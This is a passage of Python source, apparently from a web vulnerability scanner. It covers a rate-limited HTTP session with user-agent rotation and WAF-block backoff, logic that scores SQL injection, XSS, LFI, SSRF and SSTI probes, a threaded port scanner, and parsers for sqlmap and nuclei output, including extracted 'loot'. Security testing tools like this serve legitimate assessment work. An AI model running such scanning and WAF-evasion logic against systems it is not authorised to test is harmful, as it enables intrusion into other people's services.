    if status in (403, 429, 503) and any(m in head for m in BLOCK_BODY):
        return True
    if status == 503 and ("retry-after" in low_hdr or "cf-ray" in low_hdr):
        return True
    if status == 418:
        return True
    return False


# ============================================================ rate limit
class RateLimiter:
    def __init__(self, rps=10, burst=None):
        self.rps = max(0.2, float(rps))
        self.burst = burst or max(2, int(self.rps))
        self.state = {}
        self.lock = threading.Lock()

    def acquire(self, host):
        while True:
            with self.lock:
                now = time.time()
                toks, ts = self.state.get(host, (self.burst, now))
                toks = min(self.burst, toks + (now - ts) * self.rps)
                if toks >= 1:
                    self.state[host] = (toks - 1, now)
                    return
                wait = (1 - toks) / self.rps
            time.sleep(min(wait, 1.0))

    def backoff(self, host, secs):
        with self.lock:
            self.state[host] = (0.0, time.time() + secs)


# ============================================================ conn pool
class _Pool:
    def __init__(self):
        self.idle = defaultdict(list)
        self.lock = threading.Lock()

    def take(self, key):
        with self.lock:
            bucket = self.idle.get(key)
            while bucket:
                conn, ts = bucket.pop()
                if time.time() - ts < POOL_IDLE_TTL:
                    try:
                        if conn.sock is not None:
                            return conn
                    except Exception:
                        pass
        return None

    def give(self, key, conn):
        with self.lock:
            bucket = self.idle[key]
            if len(bucket) >= POOL_MAX_IDLE:
                try:
                    conn.close()
                except Exception:
                    pass
                return
            bucket.append((conn, time.time()))

    def clear(self):
        with self.lock:
            for bucket in self.idle.values():
                for conn, _ in bucket:
                    try:
                        conn.close()
                    except Exception:
                        pass
            self.idle.clear()


POOL = _Pool()


def _decode_body(raw, enc):
    enc = (enc or "").lower()
    try:
        if "br" in enc and _brotli:
            return _brotli.decompress(raw)
        if "gzip" in enc:
            return gzip.decompress(raw)
        if "deflate" in enc:
            try:
                return zlib.decompress(raw)
            except Exception:
                return zlib.decompress(raw, -zlib.MAX_WBITS)
    except Exception:
        pass
    return raw


# ============================================================ session
class Net:
    """Keep-alive HTTP session: limiter, retries, cookies, proxy, block-aware."""

    def __init__(self, rps=10, concurrency=10, proxy="", rotate_ua=True,
                 timeout=DEFAULT_TIMEOUT, retries=2, delay=(0.0, 0.2), jitter=0.2):
        self.limiter = RateLimiter(rps)
        self.proxy = proxy
        self.rotate_ua = rotate_ua
        self.timeout = timeout
        self.retries = retries
        self.delay = delay
        self.jitter = jitter
        self.cookies = CookieStore()
        self.sem = threading.Semaphore(max(1, concurrency))
        self.lock = threading.Lock()
        self.requests = 0
        self.blocks = 0
        self.errors = 0
        self.bytes_in = 0
        self.last = None

    # ---------------------------------------------------------- connection
    def _connect(self, scheme, host, port, timeout):
        if self.proxy:
            pp = urllib.parse.urlparse(self.proxy if "://" in self.proxy
                                       else "http://" + self.proxy)
            ph, pp_port = pp.hostname, pp.port or 8080
            if scheme == "https":
                c = http.client.HTTPConnection(ph, pp_port, timeout=timeout)
                c.set_tunnel(host, port)
                c.connect()
                ctx = ssl_ctx()
                c.sock = ctx.wrap_socket(c.sock, server_hostname=host)
                return c
            return http.client.HTTPConnection(ph, pp_port, timeout=timeout)
        if scheme == "https":
            return http.client.HTTPSConnection(host, port, timeout=timeout, context=ssl_ctx())
        return http.client.HTTPConnection(host, port, timeout=timeout)

    def _path(self, url, scheme, host, port):
        p = urllib.parse.urlparse(url)
        path = p.path or "/"
        if p.query:
            path += "?" + p.query
        if self.proxy and scheme == "http":
            return f"http://{host}:{port}{path}"
        return path

    def _raw_send(self, method, url, body, headers, timeout, read_cap, follow):
        p = urllib.parse.urlparse(url)
        scheme = (p.scheme or "http").lower()
        host = p.hostname or ""
        port = p.port or (443 if scheme == "https" else 80)
        if not host:
            return Resp(url, 0, "bad-url", err="no host", method=method)
        key = (scheme, host, port)
        path = self._path(url, scheme, host, port)
        conn = POOL.take(key)
        fresh = conn is None
        if fresh:
            conn = self._connect(scheme, host, port, timeout)
        h = {"Host": host if port in (80, 443) else f"{host}:{port}"}
        h.update(headers or {})
        ck = self.cookies.header_for(host)
        if ck:
            h["Cookie"] = ck
        t0 = time.time()
        try:
            conn.request(method, path, body=body, headers=h)
            raw = conn.getresponse()
            data = raw.read(read_cap)
            elapsed = time.time() - t0
            hdrs = defaultdict(list)
            for k, v in raw.getheaders():
                hdrs[k.lower()].append(v)
            flat = {k: (v[0] if len(v) == 1 else v) for k, v in hdrs.items()}
            data = _decode_body(data, flat.get("content-encoding", ""))
            self.cookies.set_from(host, raw.msg)
            if not raw.will_close:
                POOL.give(key, conn)
            else:
                try:
                    conn.close()
                except Exception:
                    pass
            r = Resp(url, raw.status, raw.reason, flat, data, elapsed, [], None,
                     method, h, body)
            with self.lock:
                self.requests += 1
                self.bytes_in += len(data)
                if r.blocked:
                    self.blocks += 1
            return r
        except Exception as e:
            try:
                conn.close()
            except Exception:
                pass
            with self.lock:
                self.errors += 1
            return Resp(url, 0, "error", err=str(e), method=method, req_headers=h,
                        req_body=body)

    # ---------------------------------------------------------- public
    def request(self, url, method="GET", body=None, headers=None, timeout=None,
                read_cap=MAX_BODY, follow=True, retries=None):
        if isinstance(body, dict):
            body = urllib.parse.urlencode(body, doseq=True).encode()
        elif isinstance(body, str):
            body = body.encode()
        h = {"User-Agent": random.choice(UA_POOL) if self.rotate_ua else UA,
             "Accept": "text/html,application/xhtml+xml,application/json,*/*;q=0.8",
             "Accept-Language": "en-US,en;q=0.9,ur;q=0.8",
             "Accept-Encoding": "gzip, deflate",
             "Connection": "keep-alive"}
        h.update(headers or {})
        host = host_of(url)
        tries = self.retries if retries is None else retries
        chain = []
        cur = url
        for attempt in range(tries + 1):
            if self.delay[1] > 0:
                time.sleep(random.uniform(*self.delay) + random.random() * self.jitter)
            self.limiter.acquire(host)
            with self.sem:
                r = self._raw_send(method, cur, body, h, timeout or self.timeout,
                                   read_cap, follow)
            r.chain = chain
            self.last = r
            if r.blocked and attempt < tries:
                self.limiter.backoff(host, 1.5 * (attempt + 1))
                time.sleep(0.5 + attempt)
                continue
            if r.status in RETRY_STATUS and attempt < tries:
                ra = r.header("retry-after")
                try:
                    wait = min(20.0, float(ra)) if ra else 0.6 * (attempt + 1)
                except Exception:
                    wait = 0.6 * (attempt + 1)
                time.sleep(wait)
                continue
            if not follow or r.status not in (301, 302, 303, 307, 308):
                return r
            loc = r.header("location")
            if not loc or len(chain) >= MAX_REDIRECTS:
                return r
            cur = urllib.parse.urljoin(cur, loc)
            chain.append((r.status, cur))
            if r.status == 303 or (r.status in (301, 302) and method == "POST"):
                method, body = "GET", None
        return r

    def raw(self, host, port=80, payload="", tls=False, timeout=8, read=65536):
        t0 = time.time()
        txt = raw_http(host, port, payload, tls=tls, timeout=timeout, read=read)
        head, _, rest = txt.partition("\r\n\r\n")
        lines = head.split("\r\n")
        status = 0
        try:
            status = int(lines[0].split()[1])
        except Exception:
            pass
        hdrs = {}
        for ln in lines[1:]:
            if ":" in ln:
                k, v = ln.split(":", 1)
                hdrs[k.strip().lower()] = v.strip()
        return Resp(f"{'https' if tls else 'http'}://{host}:{port}/", status, "",
                    hdrs, rest.encode("utf-8", "ignore"), time.time() - t0,
                    method="RAW")

    def get(self, url, **kw):
        return self.request(url, "GET", **kw)

    def post(self, url, body=None, **kw):
        return self.request(url, "POST", body=body, **kw)

    def options(self, url, **kw):
        return self.request(url, "OPTIONS", **kw)

    def put(self, url, body=None, **kw):
        return self.request(url, "PUT", body=body, **kw)

    def patch(self, url, body=None, **kw):
        return self.request(url, "PATCH", body=body, **kw)

    def delete(self, url, **kw):
        return self.request(url, "DELETE", **kw)

    def head(self, url, **kw):
        return self.request(url, "HEAD", **kw)


# ============================================================ body builders
def form_body(data):
    return urllib.parse.urlencode(data, doseq=True)


def json_body(data):
    return json.dumps(data)


def xml_body(data, root="root"):
    inner = "".join(f"<{k}>{html.escape(str(v))}</{k}>" for k, v in data.items())
    return f'<?xml version="1.0" encoding="UTF-8"?><{root}>{inner}</{root}>'


def multipart_body(fields, files=None):
    bnd = "----ibrar" + secrets.token_hex(8)
    parts = []
    for k, v in (fields or {}).items():
        parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n")
    for k, (fn, content, ctype) in (files or {}).items():
        parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"{k}\"; "
                     f"filename=\"{fn}\"\r\nContent-Type: {ctype}\r\n\r\n{content}\r\n")
    parts.append(f"--{bnd}--\r\n")
    return "".join(parts).encode(), f"multipart/form-data; boundary={bnd}"


def ct_headers(kind):
    return {"Content-Type": {"form": "application/x-www-form-urlencoded",
                             "json": "application/json",
                             "xml": "application/xml",
                             "text": "text/plain"}.get(kind, "text/plain")}


# ============================================================ normalize / similarity
def normalize(body):
    b = (body or "")[:120_000]
    for rx, rep in DYN_PATTERNS:
        b = rx.sub(rep, b)
    return re.sub(r"\s+", " ", b).strip()


def shingles(text, n=6):
    words = re.findall(r"[a-z0-9_]+", normalize(text).lower())
    if len(words) < n:
        return {tuple(words)}
    return {tuple(words[i:i + n]) for i in range(len(words) - n + 1)}


def jaccard(a, b):
    if not a or not b:
        return 0.0
    inter = len(a & b)
    union = len(a | b)
    return inter / union if union else 0.0


def similarity(a, b):
    if a == b:
        return 1.0
    if not a or not b:
        return 0.0
    sa, sb = shingles(a), shingles(b)
    j = jaccard(sa, sb)
    if abs(len(a) - len(b)) < 40 and a[:200] == b[:200]:
        j = max(j, 0.9)
    return round(j, 3)


def hdr_sig(resp):
    keys = sorted(k for k in resp.headers if k not in
                  ("date", "set-cookie", "content-length", "etag", "age", "expires",
                   "last-modified", "x-request-id", "x-runtime", "cf-ray", "server-timing"))
    return hashlib.sha1("|".join(keys).encode()).hexdigest()


def err_hit(body, sigs=SQL_ERR_SIG):
    low = (body or "")[:200_000].lower()
    return next((s for s in sigs if s in low), "")


def sig_hit(body, sigs):
    txt = (body or "")[:200_000]
    low = txt.lower()
    for s in sigs:
        if s.lower() in low:
            return s
    return ""


def detect_dbms(body):
    low = (body or "").lower()
    for db, sigs in DBMS_SIG.items():
        if any(s in low for s in sigs):
            return db
    return ""


def looks_soft_404(body):
    low = (body or "")[:20_000].lower()
    return any(m in low for m in (
        "not found", "404", "does not exist", "couldn't find", "no such",
        "page missing", "nothing here", "not here", "gone", "invalid url",
        "no results", "0 results"))


# ============================================================ differential engine
class Diff:
    __slots__ = ("status", "base_status", "len", "base_len", "len_ratio", "len_delta",
                 "sim", "noise", "time", "base_time", "time_delta", "reflected",
                 "escaped", "ctx", "err", "sig", "block", "hdr_changed", "resp",
                 "base", "body", "base_body", "param", "payload")

    def __init__(self):
        for s in self.__slots__:
            setattr(self, s, None if s not in ("reflected", "escaped", "block",
                                               "hdr_changed") else False)

    @property
    def status_changed(self):
        return self.status != self.base_status

    @property
    def len_sig(self):
        if not self.base_len:
            return self.len > 200
        return abs(self.len_delta) > max(60, self.base_len * 0.06)

    @property
    def sim_low(self):
        return self.sim is not None and self.sim < max(0.55, 0.92 - (self.noise or 0))

    def describe(self):
        bits = [f"{self.status}/{self.base_status}", f"Δlen {self.len_delta}",
                f"sim {self.sim}", f"Δt {self.time_delta:.2f}s"]
        if self.reflected:
            bits.append(f"reflect:{self.ctx}")
        if self.err:
            bits.append("errsig")
        if self.block:
            bits.append("blocked")
        return " · ".join(bits)

    # ---------------------------------------------------- verdicts
    def sqli_error(self):
        return bool(self.err) and not self.block and self.status not in (404, 500) or \
               (bool(self.err) and not self.block)

    def sqli_time(self, threshold=4.5):
        return bool(self.time_delta and self.time_delta >= threshold) and \
               not (self.base_time and self.base_time >= threshold)

    def sqli_bool(self, d_false):
        if self.block or d_false.block:
            return False
        true_like = (self.sim or 0) >= 0.80 or (not self.len_sig and not self.status_changed)
        false_diff = (d_false.sim or 0) < (self.sim or 0) - 0.12 or \
                     (d_false.len_sig and not self.len_sig) or \
                     (d_false.status_changed and not self.status_changed)
        return bool(true_like and false_diff)

    def xss(self):
        if not self.reflected:
            return False
        if self.ctx in ("html", "attr-bare", "none"):
            return any(t in (self.payload or "") for t in
                       ("<script", "<img", "<svg", "<iframe", "<body", "<details",
                        "<input", "<select", "<video", "<marquee", "<math"))
        if self.ctx in ("attr-dq", "attr-sq"):
            return self.escaped is False
        if self.ctx == "js":
            return True
        return not self.escaped

    def lfi(self):
        return bool(self.sig) and not self.block

    def ssrf(self):
        return bool(self.sig) and not self.block

    def ssti(self, expect=""):
        return bool(expect) and expect in (self.body or "") and \
               expect not in (self.base_body or "") and not self.block

    def redirect(self, marker="evil.example"):
        return marker in (self.resp.url or "") or marker in (self.body or "")[:3000]

    def reflected_any(self):
        return bool(self.reflected) and not self.block


class Baseline:
    """Calibrated reference for one (url, param, method) so deltas mean something."""

    def __init__(self, net, url, param=None, method="GET", data=None, headers=None,
                 samples=2, timeout=15):
        self.net = net
        self.url = url
        self.param = param
        self.method = method
        self.data = dict(data or {})
        self.headers = headers or {}
        self.timeout = timeout
        self.samples = samples
        self.ok = False
        self.status = 0
        self.body = ""
        self.len = 0
        self.time = 0.0
        self.sim_floor = 1.0
        self.noise = 0.0
        self.hdr = ""
        self.err = ""
        self.block = False

    def _send(self, payload=None, url=None, extra=None):
        u = url or self.url
        if self.method == "GET":
            if payload is not None and self.param:
                u = set_param(u, self.param, payload)
            return self.net.get(u, headers={**self.headers, **(extra or {})},
                                timeout=self.timeout)
        d = dict(self.data)
        if payload is not None and self.param:
            d[self.param] = payload
        h = dict(self.headers)
        h.update(extra or {})
        if not any(k.lower() == "content-type" for k in h):
            h.update(ct_headers("form"))
        return self.net.request(u, self.method, body=form_body(d), headers=h,
                                timeout=self.timeout)

    def calibrate(self):
        canary = marker("cal")
        samples = []
        for _ in range(max(1, self.samples)):
            r = self._send(canary)
            if r.status == 0 and r.err:
                time.sleep(0.4)
                r = self._send(canary)
            samples.append(r)
        if not samples:
            return self
        live = [r for r in samples if r.live] or samples
        pick = max(live, key=lambda r: len(r.body))
        self.status = pick.status
        self.body = pick.text
        self.len = len(self.body)
        self.time = pick.elapsed
        self.hdr = hdr_sig(pick)
        self.err = err_hit(self.body)
        self.block = pick.blocked
        if len(live) > 1:
            sims = [similarity(live[0].text, o.text) for o in live[1:]]
            self.sim_floor = min(sims) if sims else 1.0
            self.noise = round(max(0.0, 1.0 - self.sim_floor), 3)
        self.ok = True
        return self

    def probe(self, payload, method=None, url=None, extra=None, body_override=None):
        d = Diff()
        d.payload = payload
        d.base = self
        d.base_status = self.status
        d.base_len = self.len
        d.base_time = self.time
        d.base_body = self.body
        d.noise = self.noise
        t0 = time.time()
        if body_override is not None:
            d.resp = self.net.request(url or self.url, method or self.method,
                                      body=body_override, headers=self.headers,
                                      timeout=self.timeout)
        else:
            d.resp = self._send(payload, url, extra)
        d.time = time.time() - t0
        d.status = d.resp.status
        body = d.resp.text
        d.body = body
        d.len = len(body)
        d.len_delta = d.len - self.len
        d.len_ratio = round(d.len / self.len, 3) if self.len else None
        d.sim = similarity(self.body, body)
        d.time_delta = d.time - self.time
        d.block = d.resp.blocked
        d.hdr_changed = hdr_sig(d.resp) != self.hdr
        d.err = err_hit(body)
        d.sig = sig_hit(body, LFI_SIG + SSRF_SIG + CMDI_SIG + XXE_SIG)
        if payload:
            d.reflected = payload in body
            if d.reflected:
                d.ctx = ctx_of(payload, body)
                probe_esc = html.escape(payload)
                d.escaped = probe_esc in body and payload not in body
        return d

    def raw_probe(self, method, url, body, headers=None, ct="form"):
        h = dict(self.headers)
        h.update(ct_headers(ct))
        h.update(headers or {})
        t0 = time.time()
        r = self.net.request(url, method, body=body, headers=h, timeout=self.timeout)
        d = Diff()
        d.payload = body if isinstance(body, str) else ""
        d.base = self
        d.base_status = self.status
        d.base_len = self.len
        d.base_time = self.time
        d.base_body = self.body
        d.noise = self.noise
        d.resp = r
        d.time = time.time() - t0
        d.status = r.status
        d.body = r.text
        d.len = len(d.body)
        d.len_delta = d.len - self.len
        d.len_ratio = round(d.len / self.len, 3) if self.len else None
        d.sim = similarity(self.body, d.body)
        d.time_delta = d.time - self.time
        d.block = r.blocked
        d.err = err_hit(d.body)
        d.sig = sig_hit(d.body, LFI_SIG + SSRF_SIG + CMDI_SIG + XXE_SIG)
        return d


# ============================================================ soft 404 / probe paths
class Soft404:
    def __init__(self, net, base):
        self.net = net
        self.base = base.rstrip("/")
        self.sig = None
        self.status = None
        self.len = 0
        self.body = ""

    def learn(self):
        hits = []
        for _ in range(2):
            p = f"{self.base}/{marker('404')}{random.randint(100, 999)}.html"
            r = self.net.get(p, timeout=12)
            if r.status and not r.err:
                hits.append(r)
        if not hits:
            return self
        r = hits[-1]
        self.status = r.status
        self.len = len(r.text)
        self.body = r.text
        self.sig = similarity(hits[0].text, r.text) if len(hits) > 1 else 1.0
        return self

    def is_fake(self, resp):
        if self.status is None:
            return False
        if resp.status != self.status:
            return False
        if abs(len(resp.body) - self.len) > max(80, self.len * 0.1):
            return False
        return similarity(self.body, resp.text) > 0.88


def exists(resp, soft=None):
    if not resp or not resp.live:
        return False
    if resp.blocked:
        return True
    if soft and soft.is_fake(resp):
        return False
    if resp.status in (200, 201, 204, 301, 302, 307, 308, 401, 403):
        return not (resp.status == 404)
    return resp.status not in (404, 410)


# ============================================================ cache
class _Cache:
    def __init__(self, ttl=900, cap=600):
        self.ttl = ttl
        self.cap = cap
        self.d = OrderedDict()
        self.lock = threading.Lock()

    def _k(self, method, url, body):
        b = body if isinstance(body, (str, bytes)) else repr(body)
        return hashlib.sha1(f"{method}|{url}|{b}".encode()).hexdigest()

    def get(self, method, url, body=None):
        k = self._k(method, url, body)
        with self.lock:
            it = self.d.get(k)
            if not it:
                return None
            if time.time() - it[0] > self.ttl:
                self.d.pop(k, None)
                return None
            self.d.move_to_end(k)
            return it[1]

    def put(self, method, url, body, resp):
        k = self._k(method, url, body)
        with self.lock:
            self.d[k] = (time.time(), resp)
            self.d.move_to_end(k)
            while len(self.d) > self.cap:
                self.d.popitem(last=False)


CACHE = _Cache()


# ============================================================ legacy fetch adapter
class R:
    __slots__ = ("status", "text", "url", "headers", "err", "cached")

    def __init__(self, status=0, text="", url="", headers=None, err="", cached=False):
        self.status, self.text, self.url = status, text, url
        self.headers = headers or {}
        self.err, self.cached = err, cached

    @property
    def ok(self):
        return 200 <= self.status < 300

    @property
    def body(self):
        return self.text.encode("utf-8", "ignore")

    def json(self):
        try:
            return json.loads(self.text)
        except Exception:
            return None

    def header(self, k, d=""):
        v = self.headers.get(k.lower(), d)
        return v[0] if isinstance(v, list) and v else (v if v is not None else d)


_FETCH_NET = Net(rps=20, concurrency=16, retries=1, delay=(0.0, 0.05))


def fetch(url, timeout=15, headers=None, ttl=900, retries=2, method="GET", data=None,
          cache=True) -> R:
    if cache:
        hit = CACHE.get(method, url, data)
        if hit is not None:
            return R(hit.status, hit.text, url, hit.headers, cached=True)
    if not online(ttl=10):
        return R(0, "", url, err="offline")
    h = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}
    h.update(headers or {})
    try:
        r = _FETCH_NET.request(url, method, body=data, headers=h, timeout=timeout,
                               retries=retries)
    except Exception as e:
        return R(0, "", url, err=str(e))
    if r.err:
        return R(0, "", url, err=r.err)
    out = R(r.status, r.text, r.url, r.headers)
    if cache:
        CACHE.put(method, url, data, out)
    return out


def pull_wordlist(url, name) -> bool:
    try:
        r = fetch(url, timeout=60, ttl=86400)
        lines = [l.strip() for l in (r.text or "").splitlines()
                 if l.strip() and not l.startswith("#")]
        if len(lines) < 30:
            return False
        (WL_DIR / f"{name}.txt").write_text("\n".join(lines[:400_000]), encoding="utf-8")
        return True
    except Exception:
        return False


# ============================================================ http helper for ctx
def http(ctx, url, method="GET", data=None, headers=None, timeout=12):
    h = {"User-Agent": random.choice(ctx.ua_pool),
         "Accept": "text/html,application/json,*/*;q=0.8"}
    h.update(headers or {})
    try:
        if method == "GET":
            return ctx.mission.sreq(url, headers=h, timeout=timeout)
        body = form_body(data) if isinstance(data, dict) else data
        if isinstance(data, dict) and not any(k.lower() == "content-type" for k in h):
            h.update(ct_headers("form"))
        return ctx.mission.net.request(url, method, body=body, headers=h, timeout=timeout)
    except Exception:
        return Resp(url, 0, "", err="exc")


# ============================================================ parsers
def p_jsonl(text):
    out = []
    for line in (text or "").splitlines():
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            out.append(json.loads(line))
        except Exception:
            pass
    return out


def p_nmap(xml):
    out = []
    for m in re.finditer(r'<port protocol="(\w+)" portid="(\d+)">.*?<state state="open".*?'
                         r'(?:<service name="([^"]*)"(?:[^>]*product="([^"]*)")?'
                         r'(?:[^>]*version="([^"]*)")?)?', xml or "", re.S):
        proto, port, svc, prod, ver = m.groups()
        out.append({"kind": "port", "port": int(port), "proto": proto,
                    "banner": " ".join(x for x in (svc, prod, ver) if x)})
    for m in re.finditer(r'<hostname name="([^"]+)"', xml or ""):
        out.append({"kind": "host", "host": m.group(1)})
    return out


def p_nmap_grep(text):
    out = []
    for m in re.finditer(r"^(\d{1,5})/(tcp|udp)\s+open\s+(\S*)\s*(.*)$", text or "", re.M):
        port, proto, svc, ver = m.groups()
        out.append({"kind": "port", "port": int(port), "proto": proto,
                    "banner": f"{svc} {ver}".strip()})
    return out


def p_masscan(text):
    out = []
    for m in re.finditer(r"Discovered open port (\d+)/(\w+) on ([\d.]+)", text or ""):
        out.append({"kind": "port", "port": int(m.group(1)), "proto": m.group(2),
                    "banner": "masscan"})
    return out


def p_nuclei(text):
    out = []
    for d in p_jsonl(text):
        info = d.get("info") or {}
        sev = (info.get("severity") or "info").lower()
        if sev not in SEV_W:
            sev = "info"
        name = info.get("name") or d.get("template-id") or "nuclei"
        out.append({"kind": "finding", "sev": sev, "title": f"nuclei: {name}",
                    "url": d.get("matched-at") or d.get("host") or "",
                    "detail": (info.get("description") or "")[:400],
                    "evidence": str(d.get("extracted-results") or d.get("matcher-name") or "")[:400],
                    "refs": info.get("reference") or [],
                    "cwe": str((info.get("classification") or {}).get("cwe-id") or ""),
                    "conf": 0.93})
    for m in re.finditer(r"^\[(critical|high|medium|low|info)\]\s+\[([^\]]+)\]\s+"
                         r"\[([^\]]*)\]\s+(\S+)", text or "", re.M):
        sev, name, matcher, u = m.groups()
        out.append({"kind": "finding", "sev": sev, "title": f"nuclei: {name}",
                    "url": u, "detail": f"matcher={matcher}", "evidence": m.group(0),
                    "conf": 0.92})
    return out


def p_httpx(text):
    out = []
    for d in p_jsonl(text):
        u = d.get("url") or d.get("input") or ""
        if not u:
            continue
        out.append({"kind": "live", "url": u, "status": d.get("status_code"),
                    "title": d.get("title") or "", "tech": d.get("tech") or []})
    for m in re.finditer(r"^(\S+)\s+\[(\d{3})\]", text or "", re.M):
        out.append({"kind": "live", "url": m.group(1), "status": int(m.group(2))})
    return out


def p_ffuf(text):
    out = [{"kind": "path", "url": d.get("url") or "", "status": d.get("status"),
            "len": d.get("length")} for d in p_jsonl(text)]
    for m in re.finditer(r"^(\S+)\s+\[Status:\s*(\d{3}), Size:\s*(\d+)", text or "", re.M):
        out.append({"kind": "path", "url": m.group(1), "status": int(m.group(2)),
                    "len": int(m.group(3))})
    return out


def p_whatweb(text):
    out = []
    for line in (text or "").splitlines():
        for m in re.finditer(r"\[([^\]]{2,40})\]", line):
            out.append({"kind": "tech", "name": m.group(1)})
    return out


def p_sqlmap(text):
    out = []
    for m in re.finditer(r"Parameter:\s+(\S+)\s+\(([A-Z]+)\)", text or ""):
        out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-89",
                    "title": f"SQL injection: {m.group(1)} ({m.group(2)})",
                    "evidence": m.group(0), "conf": 0.95})
    for m in re.finditer(r"(?:available databases|fetching tables)[^\n]*\n"
                         r"((?:\s*\[\*\][^\n]*\n)+)", text or ""):
        out.append({"kind": "loot", "key": "sqlmap", "val": m.group(1)[:800]})
    return out


def p_nikto(text):
    out = []
    for m in re.finditer(r"^\+\s+(\S+?)(?::\s*(.*))?$", text or "", re.M):
        if m.group(1).startswith(("/", "http")):
            out.append({"kind": "finding", "sev": "low", "title": f"nikto: {m.group(1)}",
                        "detail": (m.group(2) or "")[:200], "conf": 0.65})
    return out


def p_wafw00f(text):
    out = []
    for m in re.finditer(r"(?:is behind|Detected|identified)[:\s]+([A-Za-z0-9 ._\-]{2,40})",
                         text or "", re.I):
        out.append({"kind": "info", "title": "WAF detected", "detail": m.group(1).strip()})
    return out


def p_generic(text):
    """Catch-all: open ports, paths, subdomains, URLs, findings markers."""
    out = p_nmap_grep(text)
    for m in re.finditer(r"^(\/[^\s\[\]]{1,120})\s+\[Status:\s*(\d{3})", text or "", re.M):
        if m.group(2) in ("200", "201", "301", "302", "401", "403", "500"):
            out.append({"kind": "path", "url": m.group(1), "status": int(m.group(2))})
    for m in re.finditer(r"^\[?\+?\]?\s*https?://(\S+)", text or "", re.M):
        out.append({"kind": "host", "host": m.group(1).split("/")[0]})
    for m in re.finditer(r"VULNERABLE[^\n]*", text or ""):
        out.append({"kind": "finding", "sev": "high", "title": "marker: VULNERABLE",
                    "evidence": m.group(0)[:200], "conf": 0.8})
    return out


PARSERS = {"nuclei": p_nuclei, "httpx": p_httpx, "ffuf": p_ffuf, "whatweb": p_whatweb,
           "sqlmap": p_sqlmap, "nikto": p_nikto, "wafw00f": p_wafw00f,
           "nmap": p_nmap_grep, "masscan": p_masscan, "generic": p_generic}


def parse_tool(name, text):
    fn = PARSERS.get(name)
    if not fn:
        return []
    try:
        return fn(text) or []
    except Exception:
        return []


# ============================================================ extractors
def extract_urls(text, base=""):
    out = set()
    for m in re.finditer(r"""(?:https?:)?//[^\s"'<>\)\]]+""", text or ""):
        u = m.group(0)
        if u.startswith("//"):
            u = "https:" + u
        out.add(u.rstrip(".,;:"))
    for m in re.finditer(r"""["'](/[A-Za-z0-9._~%!$&'()*+,;=:@/\-]{2,120})["']""", text or ""):
        out.add(urllib.parse.urljoin(base or "https://x/", m.group(1)))
    return {u for u in out if u.startswith("http")}


def extract_paths(text):
    out = set()
    for m in re.finditer(r"""["'](/[A-Za-z0-9._~%!$&'()*+,;=:@/\-]{1,120})["']""", text or ""):
        p = m.group(1)
        if not re.search(r"\.(png|jpg|jpeg|gif|svg|woff2?|ttf|eot|ico)$", p, re.I):
            out.add(p)
    return out


def extract_js(text, base=""):
    out = set()
    for m in re.finditer(r"""<script[^>]+src=["']([^"']+)""", text or "", re.I):
        out.add(urllib.parse.urljoin(base or "https://x/", m.group(1)))
    for m in re.finditer(r"""["']([^"']{3,120}\.js(?:\?[^"']*)?)["']""", text or ""):
        out.add(urllib.parse.urljoin(base or "https://x/", m.group(1)))
    return out


def extract_forms(text, base=""):
    out = []
    for fm in re.findall(r"<form[^>]*>(.*?)</form>", text or "", re.S | re.I):
        act = re.search(r'action=["\']([^"\']+)', fm)
        url = urllib.parse.urljoin(base or "https://x/", act.group(1)) if act else base
        fields = re.findall(r'<(?:input|textarea|select)[^>]*name=["\']([^"\']+)', fm, re.I)
        types = re.findall(r'<input[^>]*type=["\']([^"\']+)', fm, re.I)
        meth = "POST" if re.search(r'method=["\']post', fm, re.I) else "GET"
        if fields:
            out.append({"url": url, "method": meth, "fields": fields,
                        "password": any(t.lower() == "password" for t in types)})
    return out


def extract_emails(text):
    return set(m.group(0).lower() for m in RE_MAIL.finditer(text or ""))


def extract_links(text, base=""):
    out = set()
    for m in re.finditer(r"""href=["']([^"'#]+)""", text or "", re.I):
        u = urllib.parse.urljoin(base or "https://x/", m.group(1))
        if u.startswith("http"):
            out.add(u)
    return out


def extract_params(url):
    return list(urllib.parse.parse_qs(urllib.parse.urlparse(url).query))


def extract_comments(text):
    out = re.findall(r"<!--(.*?)-->", text or "", re.S)[:40]
    return [c.strip()[:400] for c in out if c.strip()]


def high_entropy_strings(text, minlen=24, threshold=3.6, cap=40):
    out = []
    for m in re.finditer(r"[A-Za-z0-9+/=_\-]{%d,200}" % minlen, text or ""):
        s = m.group(0)
        if ent(s) >= threshold and not s.isdigit():
            out.append(s)
        if len(out) >= cap:
            break
    return out


def looks_login(body):
    if not body:
        return False
    low = body[:400_000].lower()
    if "<form" not in low:
        return False
    return bool(re.search(r"<input[^>]+type=[\"']?password", low)
                or re.search(r"<input[^>]+name=[\"']?(?:pass|pwd|password)", low))


def csrf_fields(body):
    return re.findall(r'<input[^>]+name=["\']([^"\']*(?:csrf|token|nonce|authenticity)'
                      r'[^"\']*)["\'][^>]*value=["\']([^"\']*)', body or "", re.I)
# ============================================================ PART 3/6
def _b(ctx):
    return (ctx.base or ctx.m.target).rstrip("/")


def _stop(ctx):
    return bool(getattr(ctx.mission, "stop", False))


def _port_workers():
    return 100 if IS_ANDROID else 160


def _probe_port(host, p, timeout=0.8):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        return s.connect_ex((host, p)) == 0
    except Exception:
        return False
    finally:
        try:
            s.close()
        except Exception:
            pass


def _banner(host, port, send=b"", tls=False, timeout=3):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        if tls:
            s = ssl_ctx().wrap_socket(s, server_hostname=host)
        if send:
            s.sendall(send)
        s.settimeout(timeout)
        data = s.recv(2048).decode("utf-8", "ignore")
        s.close()
        return data
    except Exception:
        return ""


# ============================================================ ports
def fb_portscan(ctx, target, top=True):
    host = ctx.host(target)
    ip = doh_resolve_host(host) or host
    ports = TOP_PORTS if top else range(1, 2049)
    found, lock = [], threading.Lock()

    def probe(p):
        if _stop(ctx):
            return
        if _probe_port(ip, p):
            with lock:
                found.append(p)

    with ThreadPoolExecutor(max_workers=_port_workers()) as ex:
        list(ex.map(probe, list(ports)))
    out = []
    for p in sorted(found):
        b = _banner(ip, p, b"\r\n", tls=p in (443, 8443, 9443))
        out.append({"kind": "port", "port": p, "proto": "tcp",
                    "banner": (b.splitlines()[0][:140] if b else SERVICE.get(p, "?"))})
        for rx, sev, cve, desc in CVE_SIG:
